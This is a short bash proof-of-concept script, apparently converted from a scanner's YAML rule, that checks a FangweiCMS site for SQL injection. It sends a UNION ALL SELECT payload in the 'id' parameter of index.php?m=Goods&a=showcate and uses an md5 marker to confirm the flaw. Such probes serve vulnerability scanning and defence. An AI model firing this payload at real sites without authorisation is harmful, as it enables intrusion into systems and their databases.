#!/bin/bash
# Converted from pocs\fangweicms-sqli.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php?m=Goods&a=showcate&id=103%20UNION%20ALL%20SELECT%20CONCAT%28md5($rand)%29%23"
